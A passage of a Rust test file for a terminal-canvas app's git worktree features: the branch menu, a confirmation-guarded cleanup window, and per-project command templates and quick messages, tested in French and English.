    let names = ["copie principale", "invoices", "shop-taxes"];
    names.into_iter().filter(|name| h.query_by_label(name).is_some_and(|n| pressed(&n))).map(String::from).collect()
}

#[test]
fn the_branch_menu_lists_worktrees_and_opens_their_changes() {
    use tcanvas::features::changes::view_key;
    let dir = temp_dir("worktrees-view");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop"), worktree_changes("p-shop", "/home/me/shop", "main", "front.rs")]);
    steps(&mut h, 3);
    assert!(!h.state().world.changes_open);

    branch_menu(&mut h);
    assert_eq!(marked_worktrees(&h), Vec::<String>::new(), "the panel is closed");
    h.get_by_label("invoices").click();
    steps(&mut h, 3);
    assert!(h.state().world.changes_open, "the panel opens");
    let path = "/home/me/shop/.claude/worktrees/invoices";
    let key = view_key("p-shop", path);
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::Watch { key: key.clone(), path: path.into() }), "the agent watches the worktree");
    h.state_mut().dispatch(vec![worktree_changes(&key, path, "feat/invoices", "pdf.rs")]);
    steps(&mut h, 3);
    assert!(h.query_by_label(path).is_some());
    assert_eq!(h.query_all_by_label("feat/invoices").count(), 1, "in the panel");
    assert!(h.query_by_label("pdf.rs").is_some());
    assert!(h.query_by_label("front.rs").is_none(), "not the main checkout's files");
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::Diff { key: key.clone(), file: "pdf.rs".into() }));
    // The group's own count is still that of its folder.
    assert_eq!(h.state().world.change_counts.get("p-shop"), Some(&1));

    // The main checkout (it holds the group's folder) brings the group's folder back.
    branch_menu(&mut h);
    assert_eq!(marked_worktrees(&h), ["invoices"]);
    h.get_by_label("copie principale").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("front.rs").is_some());
    assert!(h.query_by_label("pdf.rs").is_none());
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::Unwatch { key }), "the worktree is no longer watched");
}

#[test]
fn the_worktree_hint_in_english() {
    let dir = temp_dir("worktrees-view-en");
    let mut h = harness_in(&dir, Lang::En);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    branch_menu(&mut h);
    let at = h.get_by_label("feat/invoices").rect().center();
    h.hover_at(at);
    steps(&mut h, 60);
    assert!(h.query_by_label_contains("Show the changes of this worktree").is_some());
}

#[test]
fn relinking_the_same_folder_keeps_the_worktrees() {
    let dir = temp_dir("worktrees-relink");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::SetProjectCwd("p-shop".into(), Some("/home/me/shop".into()))]);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Branche main et 2 autres").is_some(), "same folder: worktrees kept");
    assert!(h.query_by_label("Branche : feat/invoices · invoices").is_some(), "badges kept");
    h.state_mut().dispatch(vec![Event::SetProjectCwd("p-shop".into(), Some("/home/me/blog".into()))]);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Branche main").is_none(), "another folder: wait for its own list");
}

#[test]
fn the_branch_menu_in_english() {
    let dir = temp_dir("worktrees-en");
    let mut h = harness_in(&dir, Lang::En);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    branch_menu(&mut h);
    for label in [
        "Branch main and 2 more, 1 to review, 1 to clean up, 1 with uncommitted changes",
        "main checkout",
        "merged",
        "no terminal",
        "New worktree…",
        "Clean up worktrees (1)…",
        "Branch: main",
        "Branch: feat/invoices · invoices",
    ] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
}

#[test]
fn the_folder_picker_tells_a_worktree_from_a_repository() {
    let dir = temp_dir("picker-worktree");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    steps(&mut h, 3);
    h.get_by_label("Dossier du projet api").click();
    steps(&mut h, 2);
    let Some(protocol::AgentCmd::ListDir { path }) = h.state().agent_sent().last().cloned() else { panic!("the picker asks the agent") };
    let listing = |worktree: bool| {
        Event::Agent(AgentEvent::DirListing(protocol::DirListing {
            request: path.clone(),
            path: Some("/home/me/shop-taxes".into()),
            parent: Some("/home/me".into()),
            git: true,
            worktree,
            held: false,
            dirs: vec![],
            error: None,
        }))
    };
    h.state_mut().dispatch(vec![listing(true)]);
    steps(&mut h, 2);
    assert!(h.query_by_label("worktree git").is_some());
    assert!(h.query_by_label("dépôt git").is_none());
    // A later answer for the same request is ignored once received: navigate again first.
    h.get_by_label("Dossier personnel").click();
    steps(&mut h, 2);
    let Some(protocol::AgentCmd::ListDir { path: home }) = h.state().agent_sent().last().cloned() else { panic!("the picker asks the agent") };
    let repo = protocol::DirListing { request: home, path: Some("/home/me/shop".into()), parent: Some("/home/me".into()), git: true, worktree: false, held: false, dirs: vec![], error: None };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::DirListing(repo))]);
    steps(&mut h, 2);
    assert!(h.query_by_label("dépôt git").is_some());
    assert!(h.query_by_label("worktree git").is_none());
}

// --- Worktree cleanup ------------------------------------------------------------------------

fn sent_cleanups(h: &Harness<'_, App>) -> Vec<protocol::Cleanup> {
    h.state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::Cleanup { key, action } if key == "p-shop" => Some(action.clone()),
            _ => None,
        })
        .collect()
}

fn cleaned(action: protocol::Cleanup, deleted_branch: Option<&str>, problem: Option<protocol::Problem>) -> Event {
    Event::Agent(AgentEvent::Cleaned { key: "p-shop".into(), action, deleted_branch: deleted_branch.map(String::from), problem })
}

/// Group `shop` open with its worktrees, and the cleanup window open.
fn cleanup_window(h: &mut Harness<'_, App>, list: Event, button: &str) {
    shop_group(h);
    h.state_mut().dispatch(vec![list]);
    steps(h, 3);
    branch_menu(h);
    h.get_by_label(button).click();
    steps(h, 3);
    assert!(h.state().worktrees.cleanup_open());
    h.event(egui::Event::PointerGone);
    steps(h, 1);
}

/// Text of the label containing `start` (a multi-line label carries it as its value).
fn text_of(h: &Harness<'_, App>, start: &str) -> String {
    use egui_kittest::kittest::NodeT;
    let node = h.get_by_label_contains(start);
    node.value().or_else(|| node.accesskit_node().label()).unwrap_or_default()
}

fn seen(ignored: &[&str]) -> protocol::Ignored {
    protocol::Ignored::from_paths(ignored.iter().map(|s| s.to_string()).collect())
}

fn measured(path: &str, mb: u64, ignored: &[&str]) -> Event {
    let size = protocol::WorktreeSize { path: path.into(), bytes: Some(mb * 1024 * 1024), ignored: Some(seen(ignored)) };
    Event::Agent(AgentEvent::WorktreeSizes { key: "p-shop".into(), sizes: vec![size] })
}

/// The agent's answers for these folders: no ignored file in any.
fn measured_all(h: &mut Harness<'_, App>, paths: &[&str]) {
    let events = paths.iter().map(|p| measured(p, 1, &[])).collect();
    h.state_mut().dispatch(events);
    steps(h, 2);
}

#[test]
fn a_merged_worktree_is_removed_only_after_confirmation() {
    let dir = temp_dir("cleanup");
    let mut h = harness(&dir);
    cleanup_window(&mut h, shop_worktrees("p-shop"), "Nettoyer les worktrees (1)…");
    assert!(h.query_by_label("Nettoyer les worktrees - shop").is_some(), "titled with its group");
    assert!(h.query_by_label("Supprimables sans risque").is_some() && h.query_by_label("Conservés").is_some());
    // The kept ones, with their reason.
    assert!(h.query_by_label("pas fusionnée dans main").is_some(), "invoices: unmerged");
    assert_eq!(h.query_all_by_label("copie principale").count(), 2, "its name and its reason");

    // Sizes: asked when the window opens, for the removable ones only.
    let sizes: Vec<_> = h.state().agent_sent().iter().filter(|c| matches!(c, protocol::AgentCmd::WorktreeSizes { .. })).cloned().collect();
    assert_eq!(sizes, vec![protocol::AgentCmd::WorktreeSizes { key: "p-shop".into(), paths: vec!["/home/me/shop-taxes".into()] }]);
    assert!(h.query_by_label("… à récupérer").is_some());
    h.state_mut().dispatch(vec![measured("/home/me/shop-taxes", 340, &[".env"])]);
    steps(&mut h, 2);
    assert!(h.query_by_label("340 Mo").is_some() && h.query_by_label("340 Mo à récupérer").is_some());

    // One click asks; nothing is sent before the confirmation, and Enter does not confirm.
    h.get_by_label("Supprimer…").click();
    steps(&mut h, 2);
    assert!(sent_cleanups(&h).is_empty());
    assert!(h.query_by_label("Supprimer définitivement ?").is_some());
    // Its ignored files are listed again: until the answer, the button does nothing.
    let asked = h.state().agent_sent().iter().filter(|c| matches!(c, protocol::AgentCmd::WorktreeSizes { .. })).count();
    assert_eq!(asked, 2, "asked again when the confirmation opens");
    assert!(text_of(&h, "Ceci supprime :").contains("fichiers ignorés : pas encore listés"));
    h.get_by_label("Supprimer").click();
    steps(&mut h, 2);
    assert!(sent_cleanups(&h).is_empty(), "not clickable before the ignored files are listed");
    h.state_mut().dispatch(vec![measured("/home/me/shop-taxes", 340, &[".env", "target/"])]);
    steps(&mut h, 2);
    let text = text_of(&h, "Ceci supprime :");
    assert!(text.contains("le dossier /home/me/shop-taxes") && text.contains("la branche taxes"), "{text}");
    assert!(text.contains("ignorés, supprimés aussi : .env, target/") && text.contains("bases de données locales"), "{text}");
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert!(sent_cleanups(&h).is_empty(), "Enter does not delete");
    assert!(h.query_by_label("Supprimer définitivement ?").is_some(), "still asking");
    h.get_by_label("Supprimer").click();
    steps(&mut h, 2);
    let removal = protocol::Cleanup::RemoveWorktree { path: "/home/me/shop-taxes".into(), delete_branch: Some("taxes".into()), ignored: seen(&[".env", "target/"]) };
    assert_eq!(sent_cleanups(&h), vec![removal.clone()], "with the ignored files the user saw");
    assert!(h.query_by_label("Supprimer définitivement ?").is_none());
    assert!(h.query_by_label("en cours…").is_some(), "waiting for the agent");
    assert!(h.query_by_label("Tout supprimer (0)…").is_some(), "remove all does not send it again");

    // The agent refuses (a terminal opened there meanwhile): shown in place, translated.
    let refusal = protocol::Problem::WorktreeKept { path: "/home/me/shop-taxes".into(), reason: protocol::KeepReason::HasTerminal };
    h.state_mut().dispatch(vec![cleaned(removal.clone(), None, Some(refusal))]);
    steps(&mut h, 2);
    assert!(h.query_by_label("/home/me/shop-taxes conservé : un terminal y est ouvert").is_some());
    assert!(h.query_by_label("en cours…").is_none() && h.query_by_label("Supprimer…").is_some(), "offered again");
    // Then it goes through: the item is gone at once, before the agent's next scan.
    h.state_mut().dispatch(vec![cleaned(removal, Some("taxes"), None)]);
    steps(&mut h, 2);
    assert!(h.query_by_label("Supprimés : /home/me/shop-taxes et la branche taxes").is_some());
    assert!(h.query_by_label("Supprimer…").is_none(), "not offered while the list catches up");
    h.state_mut().dispatch(vec![shop_worktrees("p-shop")]);
    steps(&mut h, 2);
    assert!(h.query_by_label("Supprimer…").is_none(), "a stale list does not bring it back");
}

#[test]
fn bulk_removal_lists_everything_and_the_branch_option_is_honored() {
    let dir = temp_dir("cleanup-bulk");
    let mut h = harness(&dir);
    let Event::Agent(AgentEvent::Worktrees(mut list)) = shop_worktrees("p-shop") else { unreachable!() };
    let extra = protocol::Worktree { merged: Some(true), branch_deletable: true, ..worktree("/home/me/shop-ship", false, "ship") };
    let gone = protocol::Worktree { prunable: true, dirty: None, ..worktree("/home/me/shop-old", false, "old") };
    // Merged into origin/main only: its branch would be refused by `git branch -d`.
    let behind = protocol::Worktree { merged: Some(true), branch_deletable: false, ..worktree("/home/me/shop-behind", false, "behind") };
    list.worktrees.extend([extra, gone, behind]);
    list.merged_branches = vec![protocol::MergedBranch { name: "fix/typo".into(), last_commit: None }];
    cleanup_window(&mut h, Event::Agent(AgentEvent::Worktrees(list)), "Nettoyer les worktrees (5)…");
    assert!(h.query_by_label("dossier disparu : à élaguer").is_some());
    assert!(h.query_by_label("fix/typo").is_some());

    // With the branches: only those git will accept.
    let three = ["/home/me/shop-taxes", "/home/me/shop-ship", "/home/me/shop-behind"];
    h.get_by_label("Tout supprimer (3)…").click();
    steps(&mut h, 2);
    measured_all(&mut h, &three);
    let text = text_of(&h, "Ceci supprime :");
    assert!(text.contains("la branche taxes") && text.contains("la branche ship") && !text.contains("la branche behind"), "{text}");
    // Cancelling sends nothing.
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    assert!(sent_cleanups(&h).is_empty());

    // Without the branches.
    h.get_by_label("Supprimer aussi la branche fusionnée").click();
    steps(&mut h, 2);
    h.get_by_label("Tout supprimer (3)…").click();
    steps(&mut h, 2);
    measured_all(&mut h, &three);
    let text = text_of(&h, "Ceci supprime :");
    assert!(text.contains("le dossier /home/me/shop-taxes") && text.contains("le dossier /home/me/shop-ship") && text.contains("le dossier /home/me/shop-behind"), "{text}");
    assert!(!text.contains("la branche"), "{text}");
    h.get_by_label("Supprimer").click();
    steps(&mut h, 2);
    let without = |p: &str| protocol::Cleanup::RemoveWorktree { path: p.into(), delete_branch: None, ignored: seen(&[]) };
    assert_eq!(sent_cleanups(&h), vec![without("/home/me/shop-taxes"), without("/home/me/shop-ship"), without("/home/me/shop-behind")]);

    // Prune, then the merged branch: each confirmed with what goes.
    h.get_by_label("Élaguer 1 entrée introuvable…").click();
    steps(&mut h, 2);
    let text = text_of(&h, "Ceci supprime :");
    assert!(text.contains("le suivi git de /home/me/shop-old : son dossier est introuvable en ce moment") && text.contains("disque démonté ou amovible"), "{text}");
    h.get_by_label("Supprimer").click();
    steps(&mut h, 2);
    h.get_by_label("Supprimer…").click();
    steps(&mut h, 2);
    assert_eq!(text_of(&h, "Ceci supprime :"), "Ceci supprime :\n  • la branche fix/typo");
    h.get_by_label("Supprimer").click();
    steps(&mut h, 2);
    let prune = protocol::Cleanup::Prune { paths: vec!["/home/me/shop-old".into()] };
    assert_eq!(sent_cleanups(&h)[3..], [prune, protocol::Cleanup::DeleteBranch { branch: "fix/typo".into() }]);
}

#[test]
fn a_terminal_moving_in_takes_a_worktree_off_the_list() {
    let dir = temp_dir("cleanup-card");
    let mut h = harness(&dir);
    let Event::Agent(AgentEvent::Worktrees(mut list)) = shop_worktrees("p-shop") else { unreachable!() };
    list.worktrees.push(protocol::Worktree { merged: Some(true), ..worktree("/home/me/shop-ship", false, "ship") });
    cleanup_window(&mut h, Event::Agent(AgentEvent::Worktrees(list)), "Nettoyer les worktrees (2)…");
    let id = h.state().world.cards[0].id.clone();
    h.state_mut().world.card_mut(&id).unwrap().cwd = Some("/home/me/shop-ship/src".into());
    steps(&mut h, 3);
    assert!(h.query_by_label("un terminal y est ouvert").is_some());
    branch_menu(&mut h);
    assert!(h.query_by_label("Nettoyer les worktrees (1)…").is_some());
}

#[test]
fn a_long_confirmation_scrolls_and_keeps_its_buttons_on_screen() {
    let dir = temp_dir("cleanup-long");
    let mut h = harness(&dir);
    let Event::Agent(AgentEvent::Worktrees(mut list)) = shop_worktrees("p-shop") else { unreachable!() };
    for i in 0..24 {
        list.worktrees.push(protocol::Worktree { merged: Some(true), ..worktree(&format!("/home/me/shop-feature-{i:02}"), false, &format!("feature/{i:02}")) });
    }
    cleanup_window(&mut h, Event::Agent(AgentEvent::Worktrees(list)), "Nettoyer les worktrees (25)…");
    h.get_by_label("Tout supprimer (25)…").click();
    steps(&mut h, 2);
    let paths: Vec<String> = std::iter::once("/home/me/shop-taxes".to_string()).chain((0..24).map(|i| format!("/home/me/shop-feature-{i:02}"))).collect();
    measured_all(&mut h, &paths.iter().map(String::as_str).collect::<Vec<_>>());
    // The modal settles its height over a few frames.
    steps(&mut h, 30);
    let screen = Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 900.0));
    for button in ["Supprimer", "Annuler"] {
        let r = h.get_by_label(button).rect();
        assert!(screen.contains_rect(r), "{button} off screen: {r:?}");
    }
    h.get_by_label("Supprimer").click();
    steps(&mut h, 2);
    assert_eq!(sent_cleanups(&h).len(), 25);
}

#[test]
fn a_lone_main_checkout_with_merged_branches() {
    let dir = temp_dir("cleanup-lone");
    let mut h = harness(&dir);
    shop_group(&mut h);
    let list = protocol::WorktreeList {
        key: "p-shop".into(),
        repo: Some("/home/me/shop".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/shop", true, "main")],
        merged_branches: vec![protocol::MergedBranch { name: "fix/typo".into(), last_commit: None }],
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list))]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Branche main, 1 à nettoyer").is_some(), "said without opening the menu");
    branch_menu(&mut h);
    h.get_by_label("Nettoyer les worktrees (1)…").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("fix/typo").is_some());
}

/// Fifteen worktrees with long branch names: the list scrolls, everything in it is reachable, and
/// the rows under it stay in the window.
#[test]
fn a_terminal_that_does_not_fit_in_the_branch_menu_goes_to_the_next_line() {
    let dir = temp_dir("branch-menu-wrap");
    let mut h = harness_in(&dir, Lang::En);
    let _ = shop_group(&mut h);
    let mut names = Vec::new();
    for n in 0..4 {
        let id = add_card(&mut h, "terminal-of-the-shop", Pos2::ZERO);
        let card = h.state_mut().world.card_mut(&id).unwrap();
        (card.cwd, card.project) = (Some("/home/me/shop".into()), Some("p-shop".into()));
        names.push(format!("terminal-of-the-shop ({})", n + 1));
    }
    h.state_mut().dispatch(vec![shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    branch_menu(&mut h);
    let rects: Vec<Rect> = names.iter().map(|n| widget_rect(&h, n)).collect();
    assert!(rects.iter().all(|r| r.height() < 24.0), "each on one line: {rects:?}");
    assert!(rects[3].min.y > rects[0].max.y - 1.0, "on several lines: {rects:?}");
    let menu = widget_rect(&h, "New worktree…").expand(1.0).x_range();
    assert!(rects.iter().all(|r| menu.contains(r.min.x) && menu.contains(r.max.x)), "inside the menu {menu:?}: {rects:?}");
}

#[test]
fn the_branch_menu_stays_usable_with_many_worktrees() {
    let dir = temp_dir("many-worktrees");
    let mut h = harness(&dir);
    let (_, nested) = shop_group(&mut h);
    let Event::Agent(AgentEvent::Worktrees(mut list)) = shop_worktrees("p-shop") else { unreachable!() };
    let branch = |i: usize| format!("feature/a-rather-long-branch-name-that-never-fits-in-a-menu-{i:02}");
    for i in 0..12 {
        list.worktrees.insert(1, worktree(&format!("/home/me/shop-a-rather-long-feature-name-{i:02}"), false, &branch(i)));
    }
    let last = list.worktrees.iter_mut().find(|w| w.path.ends_with("shop-taxes")).unwrap();
    (last.locked, last.lock_reason) = (true, Some("on a USB drive".into()));
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list))]);
    h.set_size(Vec2::new(1000.0, 600.0));
    steps(&mut h, 3);
    branch_menu(&mut h);
    let window = Rect::from_min_size(Pos2::ZERO, Vec2::new(1000.0, 600.0));
    for row in ["Nouveau worktree…", "Nettoyer les worktrees…"] {
        assert!(window.contains_rect(widget_rect(&h, row)), "{row}: {:?}", widget_rect(&h, row));
    }
    // A branch cut in its row is whole on hover.
    let at = widget_rect(&h, &branch(11)).center();
    h.hover_at(at);
    steps(&mut h, 60);
    assert!(h.query_all_by_label_contains(&branch(11)).count() >= 2, "its row, then its hint");
    // Scrolled to the end: the last rows take their clicks.
    let bottom = |h: &Harness<'_, App>| widget_rect(h, "Nouveau worktree…").min.y;
    assert!(widget_rect(&h, "shop-taxes").min.y > bottom(&h), "below what shows");
    wheel_at(&mut h, at, -3000.0);
    steps(&mut h, 30);
    assert!(widget_rect(&h, "shop-taxes").max.y <= bottom(&h), "{:?}", widget_rect(&h, "shop-taxes"));
    let locked = widget_rect(&h, "verrouillé").center();
    h.hover_at(locked);
    steps(&mut h, 60);
    assert!(h.query_by_label("on a USB drive").is_some(), "why it is locked");
    h.get_by_label("pdf").click();
    steps(&mut h, 60);
    assert_eq!(h.state().world.focused.as_deref(), Some(nested.as_str()));
}

#[test]
fn the_cleanup_window_in_english() {
    let dir = temp_dir("cleanup-en");
    let mut h = harness_in(&dir, Lang::En);
    cleanup_window(&mut h, shop_worktrees("p-shop"), "Clean up worktrees (1)…");
    for label in ["Clean up worktrees - shop", "Safe to remove", "Kept", "not merged into main", "Also delete the merged branch", "Remove all 1…"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    let size = |h: &mut Harness<'_, App>| {
        let ignored = protocol::Ignored { shown: vec![".env".into(), "web/.env.local".into()], total: 5 };
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeSizes {
            key: "p-shop".into(),
            sizes: vec![protocol::WorktreeSize { path: "/home/me/shop-taxes".into(), bytes: None, ignored: Some(ignored) }],
        })]);
        steps(h, 2);
    };
    size(&mut h);
    assert!(h.query_by_label("unknown").is_some());
    h.get_by_label("Remove…").click();
    steps(&mut h, 2);
    assert!(text_of(&h, "This deletes:").contains("ignored files: not listed yet"));
    size(&mut h);
    let text = text_of(&h, "This deletes:");
    assert!(text.contains("folder /home/me/shop-taxes") && text.contains("branch taxes") && text.contains("ignored, deleted too: .env, web/.env.local, and 3 more"), "{text}");
    assert!(text.contains("configuration files (.env), local databases"), "{text}");
    h.get_by_label("Delete").click();
    steps(&mut h, 2);
    let removal = protocol::Cleanup::RemoveWorktree {
        path: "/home/me/shop-taxes".into(),
        delete_branch: Some("taxes".into()),
        ignored: protocol::Ignored { shown: vec![".env".into(), "web/.env.local".into()], total: 5 },
    };
    assert_eq!(sent_cleanups(&h), vec![removal.clone()]);
    let refusal = protocol::Problem::WorktreeKept { path: "/home/me/shop-taxes".into(), reason: protocol::KeepReason::Dirty };
    h.state_mut().dispatch(vec![cleaned(removal, None, Some(refusal))]);
    steps(&mut h, 2);
    assert!(h.query_by_label("/home/me/shop-taxes kept: uncommitted or untracked changes").is_some());
}

/// Group "api" (linked to `/home/me/api`), open, with the given command templates.
fn group_with_templates(h: &mut Harness<'_, App>, templates: &[(&str, &str)]) {
    linked_groups(h);
    let p = h.state_mut().world.projects.iter_mut().find(|p| p.id == "p-api").unwrap();
    p.templates = templates.iter().map(|(name, command)| tcanvas::shell::world::CommandTemplate { name: (*name).into(), command: (*command).into(), task: false }).collect();
    steps(h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(h, 45);
}

fn newest_in_api(h: &Harness<'_, App>) -> Card {
    h.state().world.members("p-api").last().unwrap().clone()
}

#[test]
fn the_group_button_still_opens_a_plain_shell_in_one_click() {
    let dir = temp_dir("plain-card");
    let mut h = harness(&dir);
    group_with_templates(&mut h, &[("Revue", "claude \"relis\"")]);
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    let card = newest_in_api(&h);
    assert_eq!(card.cwd.as_deref(), Some("/home/me/api"));
    assert_eq!(h.state().cards.pending_command(&card.id), None, "no command: the plain shell, as before");
    assert!(h.query_by_label("Revue").is_none(), "the templates stay out of the way");
}

#[test]
fn the_arrow_starts_a_terminal_from_a_template_or_a_plain_shell() {
    let dir = temp_dir("template-menu");
    let mut h = harness(&dir);
    let command = "claude \"relis l'API\"\necho $HOME";
    group_with_templates(&mut h, &[("Revue", command), ("Logs", "tail -f log/app.log")]);
    h.get_by_label("Commandes du projet api").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Commandes du projet").is_some());
    assert!(h.query_by_label("Logs").is_some());
    assert!(h.query_by_label("Modifier les commandes…").is_some());
    h.get_by_label("Revue").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Logs").is_none(), "the menu closes");
    let card = newest_in_api(&h);
    assert_eq!(card.cwd.as_deref(), Some("/home/me/api"), "in the group's folder");
    assert_eq!(h.state().cards.pending_command(&card.id), Some(command), "the template's command, as typed");

    // The button itself: a plain shell.
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    let plain = newest_in_api(&h);
    assert_ne!(plain.id, card.id);
    assert_eq!(h.state().cards.pending_command(&plain.id), None);
    assert_eq!(h.state().world.members("p-api").count(), 2);

    // Closing the card forgets its command.
    h.state_mut().dispatch(vec![Event::RemoveCard(card.id.clone())]);
    assert_eq!(h.state().cards.pending_command(&card.id), None);
}

#[test]
fn templates_are_added_edited_and_removed_in_their_dialog() {
    use egui::accesskit::Role;
    let dir = temp_dir("template-editor");
    let mut h = harness(&dir);
    group_with_templates(&mut h, &[("Vieux", "echo vieux")]);
    h.get_by_label("Commandes du projet api").click();
    steps(&mut h, 2);
    h.get_by_label("Modifier les commandes…").click();
    steps(&mut h, 2);
    assert!(h.state().projects_editing(), "the dialog keeps the keyboard");
    assert!(h.query_by_label("Commandes du projet · api").is_some());
    // Remove the old one, add a new one.
    h.get_by_label("Retirer").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Retirer").is_none(), "removed");
    // The dialog shrank: let it settle in its new place before clicking.
    steps(&mut h, 4);
    h.get_by_label("Ajouter une commande").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Retirer").is_some(), "added");
    // The search box comes first.
    let name = h.get_all_by_role(Role::TextInput).last().unwrap();
    name.focus();
    name.type_text("Tests");
    steps(&mut h, 2);
    let command = h.get_by_role(Role::MultilineTextInput);
    command.focus();
    command.type_text("cargo test 'it''s' \"$X\"");
    steps(&mut h, 2);
    h.get_by_label("Enregistrer").click();
    steps(&mut h, 2);
    assert!(!h.state().projects_editing());
    let templates = &h.state().world.project("p-api").unwrap().templates;
    assert_eq!(templates.len(), 1, "{templates:?}");
    assert_eq!((templates[0].name.as_str(), templates[0].command.as_str()), ("Tests", "cargo test 'it''s' \"$X\""));

    // Cancel changes nothing.
    h.get_by_label("Commandes du projet api").click();
    steps(&mut h, 2);
    h.get_by_label("Modifier les commandes…").click();
    steps(&mut h, 2);
    h.get_by_label("Retirer").click();
    steps(&mut h, 2);
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    assert_eq!(h.state().world.project("p-api").unwrap().templates.len(), 1);
}

#[test]
fn the_template_editor_never_loses_typed_text_by_accident() {
    use egui::accesskit::Role;
    let dir = temp_dir("template-editor-keep");
    let mut h = harness(&dir);
    group_with_templates(&mut h, &[]);
    h.get_by_label("Commandes du projet api").click();
    steps(&mut h, 2);
    h.get_by_label("Modifier les commandes…").click();
    steps(&mut h, 2);
    // Unchanged: Escape just closes.
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(!h.state().projects_editing());

    h.get_by_label("Commandes du projet api").click();
    steps(&mut h, 2);
    h.get_by_label("Modifier les commandes…").click();
    steps(&mut h, 2);
    let command = h.get_by_role(Role::MultilineTextInput);
    command.focus();
    command.type_text("claude \"un long prompt\"");
    steps(&mut h, 2);
    // A click outside the dialog keeps it.
    h.event(egui::Event::PointerButton { pos: pos2(5.0, 890.0), button: egui::PointerButton::Primary, pressed: true, modifiers: Modifiers::NONE });
    h.event(egui::Event::PointerButton { pos: pos2(5.0, 890.0), button: egui::PointerButton::Primary, pressed: false, modifiers: Modifiers::NONE });
    steps(&mut h, 3);
    assert!(h.state().projects_editing(), "still open after a click outside");
    // Escape asks first; "Continuer" goes back to the text.
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(h.query_by_label("Abandonner les modifications de ces commandes ?").is_some());
    h.get_by_label("Continuer").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Abandonner les modifications de ces commandes ?").is_none());
    assert_eq!(h.get_by_role(Role::MultilineTextInput).value().as_deref(), Some("claude \"un long prompt\""));
    // The Cancel button asks too, exactly as Escape does.
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Abandonner les modifications de ces commandes ?").is_some());
    h.get_by_label("Continuer").click();
    steps(&mut h, 2);
    assert!(h.state().projects_editing(), "Continuer keeps the editor open");
    assert_eq!(h.get_by_role(Role::MultilineTextInput).value().as_deref(), Some("claude \"un long prompt\""));
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    h.get_by_label("Abandonner").click();
    steps(&mut h, 2);
    assert!(!h.state().projects_editing());
    assert!(h.state().world.project("p-api").unwrap().templates.is_empty());
    // Nothing typed: Cancel closes at once.
    h.get_by_label("Commandes du projet api").click();
    steps(&mut h, 2);
    h.get_by_label("Modifier les commandes…").click();
    steps(&mut h, 2);
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    assert!(!h.state().projects_editing(), "Cancel with nothing typed closes directly");
}

#[test]
fn the_template_menu_in_english() {
    let dir = temp_dir("template-menu-en");
    let mut h = harness_in(&dir, Lang::En);
    group_with_templates(&mut h, &[]);
    h.get_by_label("Commands of project api").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Project commands").is_some());
    assert!(h.query_by_label("No command yet").is_some());
    h.get_by_label("Edit commands…").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Project commands · api").is_some());
    assert!(h.query_by_label("Save").is_some());
}

// --- Sending text: quick messages --------------------------------------------------------------

/// Group "api" with these quick messages and a card "srv" in it whose session the agent reported,
/// open, with an agent that delivers text; returns the card.
fn group_with_messages(h: &mut Harness<'_, App>, messages: &[(&str, &str, bool)]) -> String {
    linked_groups(h);
    let p = h.state_mut().world.projects.iter_mut().find(|p| p.id == "p-api").unwrap();
    p.messages = messages.iter().map(|(name, text, enter)| tcanvas::shell::world::QuickMessage { name: (*name).into(), text: (*text).into(), enter: *enter }).collect();
    let id = add_card(h, "srv", pos2(40.0, 40.0));
    let session = format!("tc_{id}");
    h.state_mut().dispatch(vec![
        Event::Agent(AgentEvent::Hello {
            version: "1".into(),
            add_repo: true,
            hooks: protocol::Hooks::Installed,
            send_text: true,
            tasks: true,
            task_hooks: None,
            task_links: true,
            worktree_refresh: true,
            review: true,
            merge: true,
            activity: false,
            hooks_outdated: false,
            shell: None,
            usage: false,
        }),
        Event::Agent(AgentEvent::Session(SessionInfo {
            session,
            status: TermStatus::Idle,
            command: None,
            cwd: Some("/home/me/api".into()),
            last_exit: None,
            last_duration_secs: None,
            tail: vec![],
            agent_session_id: None,
            agent_transcript: None,
            last_prompt: None,
            agent_prompt_mark: None,
            agent_turn_mark: None,
